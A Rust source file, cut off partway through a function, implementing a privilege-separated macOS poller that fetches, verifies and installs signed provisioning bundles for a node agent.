// SPDX-License-Identifier: AGPL-3.0-only
// Copyright 2026 PersonifAI LLC

//! `noo node fetch` — the macOS pull-rail poller.
//!
//! Linux nodes run `noo-fetch.sh` under a systemd timer. Macs had the pull
//! written INLINE into `noo enroll` (a 15-minute wait for the first bundle
//! and nothing afterwards), so a restage from the controller never reached
//! a Mac, and `noo enroll` could not exit like it does on Linux. This verb
//! is the same poller, native, run every minute by the `net.noomesh.fetch`
//! LaunchDaemon that enroll installs (root, so it can load the agent's
//! LaunchDaemon without a console session — the SSH/headless case).
//!
//! Adaptive cadence: while `<home>/noomesh/expect-bundle` exists (enroll
//! writes it, a successful apply removes it) every tick polls; otherwise
//! only every third tick (about 5 minutes at the tick's real pace), which is
//! why `noo cluster provision --wait` allows six.

use crate::{Globals, Unhandled};
use std::path::{Path, PathBuf};
use std::process::Command;

pub(crate) const FETCH_LABEL: &str = "net.noomesh.fetch";
pub(crate) const AGENT_LABEL: &str = "net.noomesh.node-agent";
/// The harness LaunchDaemon; loaded/unloaded by the agent per placement.
const HARNESS_LABEL: &str = "net.noomesh.harness";

/// Every external command the applier runs, by absolute system path: a bare
/// name resolves through PATH, which a manual `sudo noo node fetch` inherits
/// from the caller (H2 third review). Homebrew prefixes are never on it.
const OPENSSL: &str = "/usr/bin/openssl";
/// Unwraps a gzip-compressed bundle (controller >= 0.6.5 compresses before
/// encrypting). Absent or failing: the apply reports why and applies nothing.
const GZIP: &str = "/usr/bin/gzip";
const LAUNCHCTL: &str = "/bin/launchctl";
const ID: &str = "/usr/bin/id";
const SH: &str = "/bin/sh";
const SUDO: &str = "/usr/bin/sudo";
const ENV: &str = "/usr/bin/env";
/// The only PATH a child of the applier sees.
const SAFE_PATH: &str = "/usr/bin:/bin:/usr/sbin:/sbin";
/// Root's copy of the CLI (the fetch daemon's program) and the helper.
const NOO_ROOT_BIN: &str = "/usr/local/bin/noo";
const HOSTD_BIN: &str = "/usr/local/bin/noo-hostd";

fn run(cmd: &mut Command) -> (i32, String) {
    // External commands here are the root half of the apply (launchctl,
    // openssl over the root stage): they run with root restored, a cleared
    // environment and a fixed PATH. File work in THIS process runs as the
    // user (privs); a child that acts for the user goes through
    // `lowered_output`, which drops it completely.
    let _root = privs::root();
    output_text(cmd.env_clear().env("PATH", SAFE_PATH).output())
}

fn output_text(o: std::io::Result<std::process::Output>) -> (i32, String) {
    match o {
        Ok(o) => {
            let mut s = String::from_utf8_lossy(&o.stdout).to_string();
            s.push_str(&String::from_utf8_lossy(&o.stderr));
            (o.status.code().unwrap_or(-1), s.trim().to_string())
        }
        Err(e) => (-1, e.to_string()),
    }
}

/// Run a child AS THE USER: real, effective and saved uid all the user's, so
/// it cannot `setuid(0)` back (a child forked while merely lowered keeps real
/// uid 0 and could). Root is resumed only for the spawn itself, which is what
/// lets the child's `setgid`/`setgroups`/`setuid` succeed. Not lowered (an
/// unprivileged run): an ordinary child.
fn lowered_output(cmd: &mut Command) -> std::io::Result<std::process::Output> {
    use std::os::unix::process::CommandExt;
    cmd.env_clear().env("PATH", SAFE_PATH);
    match privs::lowered_ids() {
        Some((uid, gid)) => {
            let _r = privs::root();
            cmd.uid(uid).gid(gid).output()
        }
        None => cmd.output(),
    }
}

/// The Mac root applier runs AS THE USER by default
/// review, H2). `noo node fetch` is started as root by launchd, but almost
/// everything it touches is the user's own `~/noomesh` tree, which the user's
/// agent can rewrite at will — so a root write there could be steered by a
/// symlink or hardlink into any file on the box, and a root read could leak
/// one. `drop_to` lowers the EFFECTIVE uid/gid/groups to the user's at the
/// start of the poll (the real uid stays 0, so root can be resumed);
/// `root()` resumes root for one scope and lowers it again on drop. Default
/// deny: a write nobody wrapped runs as the user and, at worst, fails.
pub(crate) mod privs {
    use std::sync::atomic::{AtomicBool, AtomicU32, Ordering};

    static DROPPED: AtomicBool = AtomicBool::new(false);
    static UID: AtomicU32 = AtomicU32::new(0);
    static GID: AtomicU32 = AtomicU32::new(0);

    /// `user`'s (uid, primary gid) from the password database.
    pub(crate) fn lookup(user: &str) -> Option<(u32, u32)> {
        let c = std::ffi::CString::new(user).ok()?;
        let pw = unsafe { libc::getpwnam(c.as_ptr()) };
        if pw.is_null() {
            return None;
        }
        Some(unsafe { ((*pw).pw_uid, (*pw).pw_gid) })
    }

    /// Lower to `user` if this process is root; a no-op otherwise.
    pub(crate) fn drop_to(user: &str) -> Result<(), String> {
        if unsafe { libc::getuid() } != 0 || DROPPED.load(Ordering::SeqCst) {
            return Ok(());
        }
        let Some((uid, gid)) = lookup(user) else {
            return Err(format!("no such user '{user}'"));
        };
        if uid == 0 {
            return Err("refusing to run the user half of the apply as root".into());
        }
        UID.store(uid, Ordering::SeqCst);
        GID.store(gid, Ordering::SeqCst);
        lower()?;
        DROPPED.store(true, Ordering::SeqCst);
        Ok(())
    }

    /// The (uid, gid) the poll was lowered to, once it has been.
    pub(crate) fn lowered_ids() -> Option<(u32, u32)> {
        DROPPED
            .load(Ordering::SeqCst)
            .then(|| (UID.load(Ordering::SeqCst), GID.load(Ordering::SeqCst)))
    }

    fn lower() -> Result<(), String> {
        let (uid, gid) = (UID.load(Ordering::SeqCst), GID.load(Ordering::SeqCst));
        let g = gid as libc::gid_t;
        unsafe {
            if libc::setgroups(1 as _, &g) != 0 || libc::setegid(g) != 0 || libc::seteuid(uid as libc::uid_t) != 0 {
                return Err(format!("could not drop to uid {uid}: {}", std::io::Error::last_os_error()));
            }
        }
        Ok(())
    }

    fn raise() -> Result<(), String> {
        let zero: libc::gid_t = 0;
        unsafe {
            if libc::seteuid(0) != 0 || libc::setegid(0) != 0 || libc::setgroups(1 as _, &zero) != 0 {
                return Err(format!("could not resume root: {}", std::io::Error::last_os_error()));
            }
        }
        Ok(())
    }

    /// Root for the life of the guard (nested guards are no-ops).
    #[must_use]
    pub(crate) struct Root(bool);

    pub(crate) fn root() -> Root {
        if DROPPED.load(Ordering::SeqCst) && unsafe { libc::geteuid() } != 0 {
            if let Err(e) = raise() {
                eprintln!("noo node fetch: {e}");
                std::process::exit(70);
            }
            Root(true)
        } else {
            Root(false)
        }
    }

    impl Drop for Root {
        fn drop(&mut self) {
            if self.0 {
                if let Err(e) = lower() {
                    // Staying root with the user's tree ahead is the one
                    // outcome this module exists to prevent.
                    eprintln!("noo node fetch: {e} — stopping");
                    std::process::exit(70);
                }
            }
        }
    }

    /// Is the PROCESS root (real uid), whatever the effective uid is now.
    pub(crate) fn is_root_process() -> bool {
        unsafe { libc::getuid() == 0 }
    }
}

/// Write `bytes` to a root-owned path (`/usr/local/bin`, `/Library/...`, the
/// anchor and state dirs) with root resumed, through a temp file and a
/// rename. Refused unless the destination's directory and ITS parent are
/// root-owned plain directories nobody else can write (H2 third review, M4):
/// a Homebrew-owned `/usr/local/bin` would let the user swap the file root
/// later executes, so root does not install there at all.
fn root_install(bytes: &[u8], dst: &Path, mode: u32) -> Result<(), String> {
    let _r = privs::root();
    let as_root = privs::is_root_process();
    // An unprivileged run (enroll's own first apply, a developer's test) is
    // not root: nothing it writes can become root's, so there is no owner to
    // demand.
    let trusted = |p: &Path| if as_root { root_dir_trustworthy(p) } else { Ok(()) };
    root_install_with(bytes, dst, mode, &trusted, unsafe { libc::geteuid() } == 0)
}

/// `root_install` with the directory check injected (tests stand in their
/// own uid for root) and the root `fchown` switchable.
fn root_install_with(
    bytes: &[u8],
    dst: &Path,
    mode: u32,
    trusted: &dyn Fn(&Path) -> Result<(), String>,
    chown_root: bool,
) -> Result<(), String> {
    let parent = dst
        .parent()
        .filter(|p| !p.as_os_str().is_empty())
        .ok_or_else(|| format!("{}: no parent directory", dst.display()))?;
    if let Some(gp) = parent.parent().filter(|p| !p.as_os_str().is_empty()) {
        trusted(gp)?;
    }
    trusted(parent)?;
    let name = dst.file_name().ok_or_else(|| format!("{}: no file name", dst.display()))?;
    let next = parent.join(format!(".{}.noo-next", name.to_string_lossy()));
    write_new_file(&next, bytes, mode, chown_root).map_err(|e| format!("{}: {e}", dst.display()))?;
    std::fs::rename(&next, dst).map_err(|e| {
        let _ = std::fs::remove_file(&next);
        format!("{}: {e}", dst.display())
    })
}

/// Create `p` afresh — never through a symlink or onto a file someone left
/// there (a leftover is unlinked, which does not follow it) — with `mode`
/// from the moment it exists, and (as root) owned root:wheel by descriptor.
fn write_new_file(p: &Path, bytes: &[u8], mode: u32, chown_root: bool) -> std::io::Result<()> {
    use std::io::Write as _;
    use std::os::unix::fs::{OpenOptionsExt, PermissionsExt};
    let _ = std::fs::remove_file(p);
    let mut f = std::fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .mode(mode)
        .custom_flags(libc::O_NOFOLLOW)
        .open(p)?;
    f.write_all(bytes)?;
    f.set_permissions(std::fs::Permissions::from_mode(mode))?;
    if chown_root {
        std::os::unix::fs::fchown(&f, Some(0), Some(0))?;
    }
    Ok(())
}

/// Write one file of the user's tree, AS THE USER: a temp file beside it and
/// a rename, so a file left root-owned by an older applier is replaced
/// rather than written through, and a running binary is never truncated.
pub(crate) fn user_write(dst: &Path, bytes: &[u8], mode: u32) -> Result<(), String> {
    let parent = dst.parent().unwrap_or(Path::new("."));
    let name = dst.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
    let next = parent.join(format!(".{name}.noo-next"));
    write_new_file(&next, bytes, mode, false).map_err(|e| format!("{}: {e}", dst.display()))?;
    std::fs::rename(&next, dst).map_err(|e| {
        let _ = std::fs::remove_file(&next);
        format!("{}: {e}", dst.display())
    })
}

fn read_trim(p: &Path) -> Option<String> {
    std::fs::read_to_string(p).ok().map(|s| s.trim().to_string()).filter(|s| !s.is_empty())
}

/// Where a pre-#383 per-user harness would still be: its gui-domain launchd
/// target and its LaunchAgents plist. Pure, so the label and domain string
/// are pinned — `gui/<uid>/<label>` is what `launchctl bootout` wants, not
/// the plist path and not `user/<uid>`.
fn stale_user_harness(user: &str, uid: &str) -> (String, String) {
    (
        format!("gui/{uid}/{HARNESS_LABEL}"),
        format!("/Users/{user}/Library/LaunchAgents/{HARNESS_LABEL}.plist"),
    )
}

/// The user's (uid, gid): the ids the poll was lowered to, or the password
/// database's. Never a guess — `id -u` failing used to mean uid 501.
fn user_ids(user: &str) -> Option<(u32, u32)> {
    privs::lowered_ids().or_else(|| privs::lookup(user))
}

/// Where the first pass leaves the bundle for the re-exec pass.
fn reexec_bundle_path(state: &Path) -> PathBuf {
    // `state` is ROOT_STATE_DIR in the poller: root's own directory, never
    // the user's tree (H2).
    state.join("reexec-bundle.bin")
}

/// Root-only state of the fetch daemon (the re-exec handover, the stage,
/// the last-applied bundle hash).
const ROOT_STATE_DIR: &str = "/Library/Application Support/noomesh/state";

/// The last bundle this node applied. Root's copy lives in ROOT_STATE_DIR:
/// in the user's tree the user could delete or rewrite it and re-arm an
/// apply of a bundle already applied (H2 third review).
fn last_bundle_path(base: &Path, as_root: bool) -> PathBuf {
    if as_root {
        Path::new(ROOT_STATE_DIR).join("last-bundle.sha256")
    } else {
        base.join("last-bundle.sha256")
    }
}

/// `state` exists as root's own 0700 directory, under a parent nobody but
/// root can write. Checked before AND after creation (a check of an absent
/// path proves nothing about what gets created there).
fn ensure_root_state_dir(state: &Path) -> Result<(), String> {
    use std::os::unix::fs::{DirBuilderExt, PermissionsExt};
    let _r = privs::root();
    let check = privs::is_root_process();
    let parent = state.parent().filter(|p| !p.as_os_str().is_empty());
    let verify = || -> Result<(), String> {
        if check {
            if let Some(p) = parent {
                root_dir_trustworthy(p)?;
            }
            root_dir_trustworthy(state)?;
        }
        Ok(())
    };
    verify()?;
    if let Some(p) = parent {
        std::fs::DirBuilder::new()
            .recursive(true)
            .mode(0o755)
            .create(p)
            .map_err(|e| format!("{}: {e}", p.display()))?;
    }
    std::fs::DirBuilder::new()
        .recursive(true)
        .mode(0o700)
        .create(state)
        .map_err(|e| format!("{}: {e}", state.display()))?;
    let _ = std::fs::set_permissions(state, std::fs::Permissions::from_mode(0o700));
    verify()
}

/// Hand the staged blob to the CLI that is about to re-run this apply.
/// Root-only: it is the same ciphertext the controller served, but it
/// stays on disk between two processes and nobody else needs it.
fn leave_reexec_bundle(state: &Path, blob: &[u8]) -> Result<(), String> {
    ensure_root_state_dir(state)?;
    root_install(blob, &reexec_bundle_path(state), 0o600)
}

/// On the re-exec pass, the bundle the first pass left — consumed, so a
/// later ordinary tick never re-applies it. On any other pass, `None`, and
/// a leftover file (a re-exec that never ran) is cleared rather than
/// applied out of band.
fn take_reexec_bundle(state: &Path, reexec_pass: bool) -> Option<Vec<u8>> {
    let _r = privs::root();
    if privs::is_root_process() && root_dir_trustworthy(state).is_err() {
        return None;
    }
    let p = reexec_bundle_path(state);
    if !p.is_file() {
        return None;
    }
    let blob = std::fs::read(&p).ok();
    let _ = std::fs::remove_file(&p);
    if reexec_pass { blob.filter(|b| !b.is_empty()) } else { None }
}

/// The verified payloads of a bundle, by kind: read from root's stage
/// while it was root's alone. Every later decision and every byte installed
/// comes from here, never from a path the user can write (H2 third review,
/// H1 — a user stage re-read after root was dropped was a TOCTOU).
type Payloads = std::collections::BTreeMap<String, Vec<u8>>;

/// What a verified bundle asks of this node, decided from the payloads
/// alone. Pure, so a test can show that nothing on disk moves it.
#[derive(Debug, PartialEq)]
enum ApplyBranch {
    /// A signed teardown: `names` is line 1 (must be this box), then the
    /// directive.
    Teardown { names: String, purge_data: bool },
    /// A signing-key rollover: `signing-pub` and no agent-env.
    Rollover,
    /// `host-telemetry` alone.
    HostTelemetry,
    /// `fleet-secrets` alone: a credential merge.
    FleetSecrets,
    /// A provisioning: the full install chain.
    Full,
}

fn apply_branch(payloads: &Payloads) -> ApplyBranch {
    // A signed `teardown` kind (parity with noo-apply.sh §teardown): line 1
    // is the node name and must be THIS box — a teardown for node A cannot
    // be replayed to destroy node B; line 2 carries the directives. Before
    // An earlier release this kind passed the gate and fell through to the
    // full-install chain, which failed on the missing payloads AFTER the
    // controller had already seen the bundle collected — host6 reported
    // "collected" and kept heartbeating (2026-09-07).
    if let Some(td) = payloads.get("teardown") {
        let td = String::from_utf8_lossy(td);
        let mut lines = td.lines().map(str::trim);
        let names = lines.next().unwrap_or("").to_string();
        let directive = lines.next().unwrap_or("");
        let purge_data = directive.contains("purge-data") || directive.contains("factory");
        return ApplyBranch::Teardown { names, purge_data };
    }
    let has = |k: &str| payloads.contains_key(k);
    // `agent-env` in the same bundle means a full provisioning that already
    // carries these values, so each single-purpose kind falls through to it.
    //
    // A signing-key ROLLOVER bundle carries `signing-pub` (and the Linux
    // applier, which a Mac has no use for) and nothing else. The full-install
    // chain demands all six payloads, so it would fail a rollover. Install
    // the key, restart nothing: only the verifier reads it.
    if has("signing-pub") && !has("agent-env") {
        return ApplyBranch::Rollover;
    }
    // A host-telemetry bundle (`noo cluster host-telemetry apply`) carries ONE
    // file: switch off the brew tailscaled's log upload, no agent install.
    if has("host-telemetry") && !has("agent-env") {
        return ApplyBranch::HostTelemetry;
    }
    // A fleet-secrets bundle carries ONE file and installs no agent: it is a
    // credential merge, not a provisioning — take this path and hand the
    // agent a restart.
    if has("fleet-secrets") && !has("agent-env") {
        return ApplyBranch::FleetSecrets;
    }
    ApplyBranch::Full
}

/// The user's copies of the trust anchors and the enroll-time pin, read AS
/// THE USER into memory — root never opens them (H2 third review, L5).
#[derive(Default)]
struct UserAnchors {
    ca: Option<Vec<u8>>,
    signing: Option<Vec<u8>>,
    pin: Option<String>,
}

fn read_user_anchors(base: &Path) -> UserAnchors {
    UserAnchors {
        ca: std::fs::read(base.join("pki/ca.crt")).ok(),
        signing: std::fs::read(base.join("pki/signing.pub")).ok(),
        pin: read_trim(&base.join("ca.sha256")),
    }
}

/// Copy the bundle's files into `<base>` and load the agent LaunchDaemon.
/// Runs as root under launchd (lowered to `user` for the user's tree) or as
/// the user from a manual run (then the daemon load needs sudo). `me` is this
/// box's own name, read by the caller as the user.
pub(crate) fn darwin_apply(blob: &[u8], base: &Path, user: &str, me: &str, as_root: bool) -> Result<(), String> {
    // The user's files this apply needs, read AS THE USER into memory before
    // root is resumed: root never opens a path in the user's tree.
    let key = std::fs::read(base.join("birth.key"))
        .map_err(|_| format!("birth key missing at {} — re-run enroll", base.join("birth.key").display()))?;
    let user_anchors = if as_root { read_user_anchors(base) } else { UserAnchors::default() };
    // The trust decision runs as root, in a stage only root can touch: the
    // decrypt, the extraction, the anchors and the verification (H2).
    let root_guard = privs::root();
    let stage = private_stage_dir("noo-darwin-apply")?;
    let payloads = match verified_payloads(blob, &key, &stage, base, me, as_root, &user_anchors) {
        Ok(p) => p,
        Err(e) => {
            let _ = std::fs::remove_dir_all(&stage);
            return Err(e);
        }
    };
    let _ = std::fs::remove_dir_all(&stage);
    // i908: the release floor is a root record (ROOT_ANCHOR_DIR on a root
    // run): read it while root is held, before the guard drops.
    let floor_path = release_floor_path(base, as_root);
    let floor = std::fs::read_to_string(&floor_path).ok();
    drop(root_guard);
    // From here the bundle is `payloads` (verified, in memory). Nothing is
    // re-read from disk to decide what to do or what to install.
    //
    // i908: root code only from a release-signed list, never older than the
    // floor this node recorded (`crate::release_gate`). Before any branch:
    // no rollover, teardown or merge lane skips it.
    let release = crate::release_gate::darwin_check(
        &payloads, user, floor.as_deref(), env!("CARGO_PKG_VERSION"), crate::release_sig::RELEASE_PUBKEYS_HEX)?;
    let anchors = if as_root { PathBuf::from(ROOT_ANCHOR_DIR) } else { base.join("pki") };
    for d in ["bin", "pki"] {
        let _ = std::fs::create_dir_all(base.join(d));
    }
    // An anchor goes to the root-owned dir as root (from the verified bytes),
    // or — on an unprivileged run — to the user's pki.
    let install_anchor = |kind: &str, name: &str| -> Result<(), String> {
        let Some(b) = payloads.get(kind) else { return Ok(()) };
        if as_root {
            root_install(b, &anchors.join(name), 0o644)
        } else {
            user_write(&anchors.join(name), b, 0o644).map_err(|e| format!("install {name}: {e}"))
        }
    };
    let launchctl_cmd = || -> Command {
        let mut c = Command::new(if as_root { LAUNCHCTL } else { SUDO });
        if !as_root {
            c.arg(LAUNCHCTL);
        }
        c
    };
    match apply_branch(&payloads) {
        ApplyBranch::Teardown { names, purge_data } => {
            if !names.is_empty() && names != me {
                return Err(format!("teardown names '{names}' but this node is '{me}' — refusing"));
            }
            darwin_dismantle(base, as_root, purge_data);
            return Err(TEARDOWN.into());
        }
        ApplyBranch::Rollover => return install_anchor("signing-pub", "signing.pub"),
        ApplyBranch::HostTelemetry => {
            let body = String::from_utf8_lossy(&payloads["host-telemetry"]).into_owned();
            host_telemetry_binding(&body, me)?;
            return host_telemetry_darwin(user, as_root);
        }
        ApplyBranch::FleetSecrets => {
            let body = String::from_utf8_lossy(&payloads["fleet-secrets"]).into_owned();
            merge_fleet_secrets(&body, &base.join("agent.env"), me)?;
            agent_secrets_to_files(base, user, as_root)?;
            let _ = run(launchctl_cmd().args(["kickstart", "-k", &format!("system/{AGENT_LABEL}")]));
            return Ok(());
        }
        ApplyBranch::Full => {}
    }
    // The vendor CLI (i83 E1e) is judged before anything
    // installs, like the Linux applier's vendor_check.
    super::node_vendor::check(&payloads)?;
    // The user's tree, as the user, from the verified bytes.
    let inst = |kind: &str, dst: PathBuf, mode: u32| -> bool {
        payloads.get(kind).is_some_and(|b| user_write(&dst, b, mode).is_ok())
    };
    // A binary kind: skipped (and reported `=unchanged`) when the node already
    // holds exactly these bytes at that mode; installed otherwise. A missing
    // or unreadable installed file is the install path, never the skip path.
    let inst_bin = |kind: &str, dst: PathBuf, mode: u32| -> bool {
        match payloads.get(kind) {
            Some(b) if installed_matches(&dst, b, mode) => {
                crate::ui::done(&format!("noo node fetch: {kind} unchanged — already the bytes this node runs, not rewritten"));
                note_binary(kind, true, payloads.get(kind).map_or(&[][..], |b| b.as_slice()));
                true
            }
            _ => {
                let ok = inst(kind, dst, mode);
                if ok { note_binary(kind, false, payloads.get(kind).map_or(&[][..], |b| b.as_slice())); }
                ok
            }
        }
    };
    let text = |kind: &str| payloads.get(kind).map(|b| String::from_utf8_lossy(b).into_owned());
    let daemon_plist = format!("/Library/LaunchDaemons/{AGENT_LABEL}.plist");
    // What the agent loads, before this apply touches any of it.
    let inputs_before = agent_inputs_fingerprint(base, Path::new(&daemon_plist));
    // signing-pub rides with the certs: a public key, 644 like ca.crt, and
    // installing it is what moves this node off the CA-signed lane. It is
    // optional, so it is NOT part of `all_ok` — a bundle without one is a
    // pre-split bundle, not a broken one.
    let _ = install_anchor("signing-pub", "signing.pub");
    // The agent's own TLS copy under ~/noomesh/pki (below, as the user), and
    // — as root — the anchor the next apply verifies against.
    if as_root {
        let _ = install_anchor("ca.crt", "ca.crt");
    }
    let all_ok = inst("ca.crt", base.join("pki/ca.crt"), 0o644)
        && inst("node.crt", base.join("pki/node.crt"), 0o644)
        && inst("node.key", base.join("pki/node.key"), 0o600)
        && inst("agent-env", base.join("agent.env"), 0o600)
        && inst("run-agent", base.join("run-agent.sh"), 0o700)
        && inst_bin("agent-binary", base.join("bin/noo-node-agent"), 0o755);
    // The node's own NATS pair rides beside agent-env and is
    // merged into it AFTER the whole-file write, so the rendered env (which
    // carries only the shared pair) does not overwrite it. Same shape as the
    // Linux applier's merge. A bundle without it leaves the agent on the
    // shared user, which the gateway now refuses (2026-09-12).
    let creds_ok = match text("nats-creds") {
        Some(body) => match merge_nats_creds(&body, &base.join("agent.env"), me) {
            Ok(()) => { crate::ui::done("noo node fetch: node NATS credential merged into agent.env"); true }
            Err(e) => { crate::ui::warned(&format!("nats-creds not merged: {e}")); false }
        },
        None => true, // not carried: an older controller; the agent stays on whatever it has
    };
    let all_ok = all_ok && creds_ok;
    // The backend door leaves, under the agent's
    // NOO_PKI_DIR (~/noomesh/pki). Optional — a bundle from an older
    // controller carries none — but a pair that IS carried and cannot be
    // installed fails the apply: the agent would refuse that backend.
    let leaves_ok = match install_service_leaves(&payloads, &base.join("pki")) {
        Ok(done) => {
            if !done.is_empty() {
                crate::ui::done(&format!("noo node fetch: backend door leaves installed ({})", done.join(", ")));
            }
            true
        }
        Err(e) => { crate::ui::warned(&format!("backend door leaves not installed: {e}")); false }
    };
    let all_ok = all_ok && leaves_ok;
    let addon_leaves_ok = match install_addon_leaves(&payloads, &base.join("pki")) {
        Ok(done) => {
            if !done.is_empty() {
                crate::ui::done(&format!("noo node fetch: add-on door leaves installed ({})", done.join(", ")));
            }
            true
        }
        Err(e) => { crate::ui::warned(&format!("add-on door leaves not installed: {e}")); false }
    };
    let all_ok = all_ok && addon_leaves_ok;
    // Last env write of this apply (the merges above wrote plain lines, and
    // the agent binary is installed).
    let all_ok = all_ok && agent_secrets_to_files(base, user, as_root)
        .map_err(|e| crate::ui::warned(&format!("agent secrets not moved to files: {e}")))
        .is_ok();
    // The harness rides beside the agent under ~/noomesh: the
    // gateway binary, its env (merged with the NATS pair below when one is
    // carried), a runner that sources the env, and a LaunchDaemon. All
    // optional — a bundle without them is a pre-52 bundle, not a broken one.
    let _ = inst_bin("harness-binary", base.join("bin/noo-gateway"), 0o755);
    if inst("harness-env", base.join("harness.env"), 0o600) {
        if let Some(body) = text("nats-creds") {
            if let Err(e) = merge_nats_creds(&body, &base.join("harness.env"), me) {
                crate::ui::warned(&format!("nats-creds not merged into harness.env: {e}"));
            }
        }
    }
    let _ = inst("run-harness", base.join("run-harness.sh"), 0o700);
    // The vendor CLI the harness placement needs (i83 E1e): unpacked under
    // ~/noomesh/vendor, its wrapper at ~/noomesh/bin/<cli>, which
    // run-agent.sh and run-harness.sh put on PATH. Staged by the
    // controller; this node never fetches it.
    let vendor_ok = match super::node_vendor::install(&payloads, base, "/usr/bin/tar", true, &|p, b, m| user_write(p, b, m)) {
        Ok(done) => {
            for (kind, unchanged, line) in done {
                crate::ui::done(&format!("noo node fetch: {line}"));
                note_binary(kind, unchanged, payloads.get(kind).map_or(&[][..], |b| b.as_slice()));
            }
            true
        }
        Err(e) => { crate::ui::warned(&format!("vendor CLI not installed: {e}")); false }
    };
    // The harness env's secrets, judged by the installed gateway binary's
    // own marker — after both the env and the binary above.
    if let Err(e) = super::agent_secret_files::converge_harness(
        &base.join("harness.env"),
        &base.join("harness-secrets"),
        &base.join("bin/noo-gateway"),
    ) {
        crate::ui::warned(&format!("harness secrets not moved to files: {e}"));
    }
    // The privileged helper (noo-hostd) — Darwin worker mode. Root only, so
    // only when this applier runs as root (it does, under launchd). The
    // daemon installs itself as a system LaunchDaemon and is what starts
    // and stops the harness; without it the harness below is installed and
    // unmanageable, because the agent runs as the user and cannot reach the
    // system domain (host6, 2026-09-22). Mirrors noo-apply.sh: keep .prev,
    // install, let the binary install its own daemon, then require a FRESH
    // heartbeat advertising the op we need — i.e. the NEW daemon is the one
    // running — restoring .prev on failure.
    if let (true, Some(hostd_bytes)) = (as_root, payloads.get("hostd-binary")) {
        if installed_matches(Path::new(HOSTD_BIN), hostd_bytes, 0o755) {
            // Same bytes as the running helper: no swap, no `install` (which
            // restarts its daemon), no heartbeat wait. Absent or unreadable
            // is not a match, so a first install takes the path below.
            crate::ui::done("noo node fetch: hostd-binary unchanged — noo-hostd already runs these bytes, not touched");
            note_binary("hostd-binary", true, hostd_bytes);
        } else if install_hostd(hostd_bytes) {
            note_binary("hostd-binary", false, hostd_bytes);
        }
    }
    // The agent's state directory is root's again, and its working
    // subdirectories the user's, on EVERY root apply — not only when a hostd
    // was carried and installed: a bundle without one, or a refused one,
    // would otherwise leave /var/lib/noo-node-agent as an older applier left
    // it (the user's). After hostd, whose `install` creates the spool.
    if as_root {
        reclaim_agent_dirs(user);
    }
    if let Some(b) = payloads.get("harness-plist") {
        // Installed, not loaded: the agent loads it when a placement says so
        // Launchctl load/unload of this
        // label is the darwin equivalent of the Linux sudoers grant.
        if as_root {
            // root_install writes it root:wheel by descriptor. launchd
            // answers `bootstrap system` with "Bootstrap failed: 5:
            // Input/output error" for a daemon plist that is not root:wheel
            // and for a label still loaded in the user's gui domain (the
            // pre-#383 per-user LaunchAgent hostsvc used to `launchctl load
            // -w`; nothing booted it out). Both are what a correct install
            // looks like anyway, both are idempotent, so both run on every
            // apply and an existing box heals on its next restage (host6,
            // 2026-09-22).
            let dst = PathBuf::from(format!("/Library/LaunchDaemons/{HARNESS_LABEL}.plist"));
            if let Err(e) = root_install(b, &dst, 0o644) {
                crate::ui::warned(&format!("harness plist not installed: {e}"));
            }
            if let Some((uid, _)) = user_ids(user) {
                let (gui_target, agent_plist) = stale_user_harness(user, &uid.to_string());
                let _ = run(Command::new(LAUNCHCTL).args(["bootout", &gui_target]));
                let _ = std::fs::remove_file(&agent_plist);
            }
        } else {
            let dst = PathBuf::from(format!("/Users/{user}/Library/LaunchAgents/{HARNESS_LABEL}.plist"));
            let _ = user_write(&dst, b, 0o644);
        }
    }
    // The CLI rides the rail: root-owned copy for the fetch daemon, and the
    // user's own under ~/.local/bin.
    let cli_unchanged = payloads.get("cli-binary").filter(|b| !b.is_empty()).is_some_and(|cli| {
        // Both copies must already be these bytes: the user's under
        // ~/.local/bin and, when root applies, root's for the fetch daemon.
        installed_matches(&PathBuf::from(format!("/Users/{user}/.local/bin/noo")), cli, 0o755)
            && (!as_root || installed_matches(Path::new(NOO_ROOT_BIN), cli, 0o755))
    });
    if cli_unchanged {
        crate::ui::done("noo node fetch: cli-binary unchanged — the CLI already is these bytes, not rewritten");
        if let Some(c) = payloads.get("cli-binary") { note_binary("cli-binary", true, c); }
    } else if let Some(cli) = payloads.get("cli-binary").filter(|b| !b.is_empty()) {
        // The user's copy as the user (no root chmod/chown into the user's
        // tree, H2); root's copy from the verified bytes.
        let user_bin = PathBuf::from(format!("/Users/{user}/.local/bin"));
        let _ = std::fs::create_dir_all(&user_bin);
        if let Err(e) = user_write(&user_bin.join("noo"), cli, 0o755) {
            crate::ui::warned(&format!("noo node fetch: the user's CLI ({}) was not updated: {e}", user_bin.join("noo").display()));
        }
        let root_ok = as_root && match root_install(cli, Path::new(NOO_ROOT_BIN), 0o755) {
            Ok(()) => true,
            Err(e) => {
                crate::ui::warned(&format!("root CLI not updated: {e}"));
                note_root_refused("noo-cli");
                false
            }
        };
        if root_ok || !as_root {
            note_binary("cli-binary", false, cli);
        }
        if root_ok {
            crate::ui::done("noo node fetch: CLI updated from the bundle");
        } else if !as_root {
            crate::ui::done("noo node fetch: the user's CLI updated from the bundle (root's copy is the daemon's to install)");
        }
        // The rest of this apply (plist load, agent restart) should run
        // under the CLI that just arrived, not the one that fetched it:
        // a fix shipped in the bundle otherwise applies only on the NEXT
        // restage (host6, 2026-09-03). Signal the poller to re-exec — only
        // when root's copy really is the new one.
        if root_ok && std::env::var("NOO_FETCH_REEXEC").is_err() {
            let running = std::env::current_exe().ok().and_then(|p| std::fs::read(p).ok()).map(|b| {
                use sha2::{Digest, Sha256}; hex::encode(Sha256::digest(&b)) });
            let new = { use sha2::{Digest, Sha256}; hex::encode(Sha256::digest(cli)) };
            if running.as_deref() != Some(new.as_str()) {
                return Err(REEXEC.into());
            }
        }
    }
    let plist_ok = match payloads.get("agent-plist") {
        None => false,
        Some(b) if as_root => root_install(b, Path::new(&daemon_plist), 0o644).is_ok(),
        Some(b) => {
            // Unprivileged: the user's own bytes, installed by sudo.
            let tmp = base.join(".agent-plist.noo-next");
            let ok = user_write(&tmp, b, 0o644).is_ok()
                && run(Command::new(SUDO).args(["install", "-m", "644", "-o", "root", "-g", "wheel", &tmp.to_string_lossy(), &daemon_plist])).0 == 0;
            let _ = std::fs::remove_file(&tmp);
            ok
        }
    };
    if !all_ok || !plist_ok || !vendor_ok {
        return Err("bundle apply incomplete (a file was missing or unwritable)".into());
    }
    // Every install above succeeded: raise the release floor (i908).
    if let Some(v) = &release {
        let next = crate::release_gate::next_floor(floor.as_deref(), v);
